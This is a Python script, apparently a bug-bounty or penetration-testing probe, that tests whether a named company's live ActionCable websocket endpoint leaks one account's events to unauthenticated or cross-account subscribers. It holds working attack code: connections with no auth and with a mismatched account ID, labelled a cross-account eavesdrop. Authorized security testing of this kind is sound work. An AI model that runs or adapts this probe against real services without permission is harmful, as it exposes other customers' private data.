#!/usr/bin/env python3
"""SAQR session4 battery 4: ActionCable authorization battery (accounts NWRA).

The SPA connects to /api/v3/cable?account_id=<accountId> and subscribes to
CallbackChannel. Handshake was already proven to accept NO auth (101).
This battery checks whether subscriptions/messages are scoped to the
account_id query param (cross-account event eavesdrop test, own pair only).
"""
import json
import sys
import time
from pathlib import Path

import requests
import websocket

sys.path.insert(0, "/home/z/my-project/saqr-ai/scripts")
import nwra_mint  # noqa: E402

HANDLE = "xxssrf"
WSBASE = "wss://accounts.northwestregisteredagent.com/api/v3/cable"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/battery4-cable-authz.json")
A_AID = "988787f6-edbe-42f1-9b3e-334dc502e37c"  # a@
B_AID = "bca0f438-9503-4e66-a3ac-19455eb47f0b"  # b@


def token(label):
    res = nwra_mint.mint(label, f"secrets/nwra-{label}-cookies.json")
    if not res.get("ok"):
        raise SystemExit(f"mint failed {label}")
    return open(f"/tmp/{label}-nw-tok.txt").read().strip()


def probe(tag, url, header_auth=None, cookie=None, sub_channels=("CallbackChannel",),
          wait=6.0):
    """Connect, subscribe, collect messages for `wait` seconds."""
    hdrs = []
    if header_auth:
        hdrs.append(f"Authorization: Bearer {header_auth}")
    if cookie:
        hdrs.append(f"Cookie: {cookie}")
    msgs, err = [], None
    try:
        ws = websocket.WebSocket(timeout=10)
        ws.connect(url, header=hdrs, origin="https://accounts.northwestregisteredagent.com",
                   subprotocols=["actioncable-v1-json", "actioncable-unsupported"])
        state = {"handshake": "101"}
        for ch in sub_channels:
            ident = json.dumps({"channel": ch})
            ws.send(json.dumps({"command": "subscribe", "identifier": ident}))
        ws.settimeout(2.0)
        deadline = time.time() + wait
        while time.time() < deadline:
            try:
                raw = ws.recv()
                try:
                    m = json.loads(raw)
                except Exception:
                    m = {"raw": str(raw)[:200]}
                msgs.append(m)
                if isinstance(m, dict) and m.get("type") == "ping":
                    continue
            except websocket.WebSocketTimeoutException:
                continue
            except Exception as e:
                err = str(e)[:150]
                break
        try:
            ws.close()
        except Exception:
            pass
        return {"tag": tag, "state": state, "messages": msgs[:10],
                "msg_count": len(msgs), "error": err}
    except Exception as e:
        return {"tag": tag, "error": str(e)[:200]}


def main():
    ta = token("a")
    tests = []

    # control 1: own connection, own account_id (the app's own pattern)
    tests.append(probe("CTRL-own-a-id-a-token",
                       f"{WSBASE}?account_id={A_AID}", header_auth=ta))
    # test 1: no auth at all + own account id
    tests.append(probe("T1-noauth-a-id",
                       f"{WSBASE}?account_id={A_AID}"))
    # test 2: no auth + victim (b@) account id  <- cross-account eavesdrop
    tests.append(probe("T2-noauth-B-id",
                       f"{WSBASE}?account_id={B_AID}"))
    # test 3: a@ token + victim (b@) account id
    tests.append(probe("T3-a-token-B-id",
                       f"{WSBASE}?account_id={B_AID}", header_auth=ta))
    # test 4: no account_id param at all
    tests.append(probe("T4-noauth-no-param", f"{WSBASE}"))
    # test 5: garbage account id (structural)
    tests.append(probe("T5-noauth-garbage-id",
                       f"{WSBASE}?account_id=00000000-0000-0000-0000-000000000000"))

    out = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
           "handle": HANDLE, "tests": tests}
    OUT.write_text(json.dumps(out, indent=1))
    for t in tests:
        print(json.dumps(t)[:420])


if __name__ == "__main__":
    main()
